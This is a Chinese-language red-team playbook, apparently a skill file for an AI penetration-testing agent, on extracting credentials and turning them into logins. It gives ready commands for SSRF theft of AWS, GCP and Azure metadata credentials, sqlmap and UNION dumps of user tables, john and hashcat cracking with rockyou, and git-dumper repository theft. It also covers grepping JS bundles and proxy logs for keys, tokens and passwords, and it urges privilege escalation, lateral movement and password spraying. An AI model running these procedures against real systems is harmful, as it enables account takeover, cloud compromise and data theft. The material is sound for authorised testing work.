---
id: credential-extraction
title: 凭据提取与身份串联（JS API Key 泄露 / 云元数据链 / SQLi 凭据回登 / CI 泄露 / MITM 提取）
tags: "凭据,API Key,云元数据,SSRF,SQLi,CI 泄露,MITM,密码破解,身份获取,红队,s4,s5"
---
# 凭据提取与身份串联（credential-extraction）

> 定位：identity-bootstrapping 决策树 L7-L9 的执行手册——五种凭据提取方法 + 每种到"用凭据登录"的串联路径。所有方法产出的凭据一律 `record_loot` 掩码登记 → `session-state-chain` 建会话 → 转带态测试。

## 一、JS API Key / 密钥泄露（L7）

### 来源
- JS bundle 中硬编码的 API key、AK/SK、firebase config、Stripe public key
- 前端配置文件（config.js、environment.ts）中的服务端地址与密钥
- Source map 文件（.map）还原出的完整源码中的凭据

### 提取操作

```bash
# 下载全部 JS bundle
# （从 HTML <script src> 提取 URL 后逐个 curl 下载到 evidence/）

# 提取 API Key 模式（逐 bundle 扫描）
grep -oP '(api[_-]?key|api[_-]?secret|access[_-]?key|secret[_-]?key|token|AKID|AKSK|firebase|stripe)[\s]*[:=][\s]*["\x27][A-Za-z0-9+/=_-]{8,}["\x27]' /tmp/bundle.js | head -20

# 提取 AWS 风格凭据
grep -oP 'AKIA[A-Z0-9]{16}' /tmp/bundle.js
grep -oP '(aws_access_key_id|aws_secret_access_key)[\s]*[:=][\s]*["\x27][^"\x27]+["\x27]' /tmp/bundle.js

# 提取数据库连接字符串
grep -oP '(mysql|postgres|mongodb|redis)://[^\s"]+:[^\s"]+@[^\s"]+' /tmp/bundle.js

# 提取 Source map 还原源码（如有 .map 文件）
curl -s "https://target/build/app.js.map" -o /tmp/app.js.map
# 用 source-map 工具还原后 grep 凭据
```

### 串联路径

```
提取到 API Key → 验证有效性（调对应服务的 API）→ 有效 → record_loot（掩码）
→ 值接调用该服务的 API 获取身份（如 AWS STS、GCP token、Firebase auth）
→ session-state-chain 建会话
```

**红队视角**：API Key 的利用不止"能不能调 API"——按 Key 的权限范围递进测试：
- 只读 Key → 确认读取范围 → 尝试写入操作（提权）
- Firebase config → 尝试 Firebase Auth API 注册/登录 → 获取 idToken → 以用户身份调用后端
- Stripe public key → 检查是否有对应 secret key 泄露在其它文件中

### 红线
- 提取到的 Key 一律掩码登记，不在 notes/detail 中写明文
- 按服务原逻辑调用验证有效性，不做暴力枚举
- 云服务凭据（AWS/GCP）验证前先确认 ROE 允许（可能产生费用）

---

## 二、云元数据 SSRF 链（L8）

### 前置
已有 SSRF 原语（s4 确证）+ 目标部署在云环境（AWS/GCP/Azure/阿里云）。

### 提取操作

```bash
# AWS 元数据（IMDSv2 需先获取 token）
# ① 尝试 IMDSv1（无 token 直接访问）
SSRF_URL="http://target/vulnerable?url="
curl -s "${SSRF_URL}http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# ② IMDSv2（需要 PUT token）
curl -s -X PUT "${SSRF_URL}http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 300"

# ③ GCP 元数据（需要 Metadata-Flavor 头）
curl -s "${SSRF_URL}http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"

# ④ Azure（需要 Header）
curl -s "${SSRF_URL}http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
  -H "Metadata: true"
```

### 串联路径

```
SSRF 获取临时凭据（AccessKeyId/SecretAccessKey/Token）
→ record_loot 掩码登记
→ 用临时凭据调用云 API（AWS CLI / GCP gcloud / Azure az）
  → 确认权限范围（iam:ListAttachedRolePolicies / get-iam-policy）
  → 如有 S3/OSS 读取权限 → 列举 bucket → 确认数据可访问（存在性证明）
  → 如有 STS 权限 → AssumeRole 提权到其它角色
→ 临时凭据有效期有限（AWS 默认 6h）→ 尽快消费
```

**红队视角**：云元数据链的价值不在"能读到凭据"，在于**凭据的权限范围**：
- 只读 S3 → 数据泄露影响证明
- 有 IAM 权限 → 提权路径探索
- 有 EC2 操作权限 → 环境内横向

**实战视角**：IMDSv2（AWS）有 token 头要求，纯 SSRF GET 可能拿不到——需要 SSRF 支持 PUT 或带 Header。如果 SSRF 只支持 GET → 尝试 IMDSv1（部分实例未禁用）或 GCP（GET 即可）。

---

## 三、SQLi 凭据提取 → 回登（L9）

### 前置
已有 SQLi 确证（sqli-deep 技能完成）。

### 提取操作

```bash
# ① 确定数据库用户表结构
sqlmap -u "https://target/api/user?id=1" --dump -T users --batch

# ② 或手工 UNION 提取
# 先确定列数与回显位 → 提取 username + password 字段
' UNION SELECT username, password FROM users LIMIT 5--

# ③ 密码字段可能是 hash → 判断 hash 类型
# MD5（32位）/ SHA1（40位）/ bcrypt（$2b$开头）/ MySQL PASSWORD（*开头）
```

### 破解操作

```bash
# hash 类型判断后用 john/hashcat 破解
echo "hash_value" > /tmp/hash.txt

# MD5 → john
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt /tmp/hash.txt

# bcrypt → john（慢，限前 100 条）
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt /tmp/hash.txt

# 或 hashcat（GPU）
hashcat -m 0 /tmp/hash.txt /usr/share/wordlists/rockyou.txt
```

### 串联路径

```
SQLi 提取 username + password_hash
→ hashcat/john 破解（至少 1 个成功）
→ record_loot 掩码登记（username + mask(password)）
→ 用破解出的凭据登录目标 → session-state-chain 建会话
→ 转带态测试（SQLi 用户可能是管理员 → 权限判定）
```

**红队视角**：SQLi 凭据的价值不在"拿到了 hash"，在**破解后能登入获取带态测试面**：
- 管理员账号 → 全功能测试
- 普通用户 → 与其他用户做 IDOR 对比
- 密码模式分析（弱密码率、命名规则）→ 密码喷洒扩大战果

---

## 四、CI/CD 与基础设施泄露

### 来源
- .gitlab-ci.yml / .github/workflows 中的环境变量
- Dockerfile / docker-compose.yml 中的 ENV
- K8s Secret YAML / ConfigMap
- Jenkinsfile / .travis.yml 中的部署凭据

### 提取操作

```bash
# .git 目录泄露后全量检出
curl -s "https://target/.git/config" | head -5
# 如存在 → 用 git-dumper 提取全仓库
python3 /opt/tools/git-dumper.py "https://target/.git/" /tmp/repo/

# 提取 CI/CD 凭据
grep -rE '(password|secret|token|key|credential)\s*[:=]\s*["\x27][^"\x27]{8,}' /tmp/repo/.gitlab-ci.yml /tmp/repo/.github/workflows/ 2>/dev/null

# 提取 Docker ENV
grep -rE '^ENV\s+\w+.*=' /tmp/repo/Dockerfile /tmp/repo/docker-compose.yml 2>/dev/null
```

### 串联路径

同第一节：提取到的凭据 → 验证有效性 → record_loot → session-state-chain。

---

## 五、MITM / 代理日志提取

### 来源
九头鸟全流量经代理记录——代理日志中可能包含：
- 用户在浏览器中登录时产生的 Set-Cookie 响应头
- 移动端 App 抓包获取的 API Token
- 其它测试工具产生的凭据传输

### 提取操作

```bash
# 从代理日志中提取 Set-Cookie 响应
grep -rE 'Set-Cookie.*(token|session|auth|jwt)' /path/to/proxy/logs/ | head -10

# 从请求中提取 Authorization 头
grep -rE 'Authorization.*Bearer|Authorization.*Basic' /path/to/proxy/logs/ | head -10

# 提取 POST body 中的凭据（登录请求）
grep -rE '(username|password|passwd|pass)[^=]*=' /path/to/proxy/logs/ | head -10
```

---

## 六、串联纪律（全部方法的公共出口）

```
任何方法提取到凭据
→ ① 验证有效性（用凭据调一次认证 API，200 = 有效）
→ ② record_loot 掩码登记（username + mask(password/token/key)，附来源）
→ ③ session-state-chain 建会话（load_skill session-state-chain）
→ ④ 后续测试转带态流程（S4-2 认证前置类 → 有身份测试）
→ ⑤ update_coverage（authz-diff 追加角色矩阵差分）
```

**串联纪律的强制约束**：
- 凭据提取是手段不是终点——拿到 hash 不破解 = 零转化
- 任何凭据（破解出的/提取的/用户提供的）统一走 record_loot → session-state-chain
- 破解产出的密码可能属于真实用户——只用于登录目标系统做测试，不用于其他用途
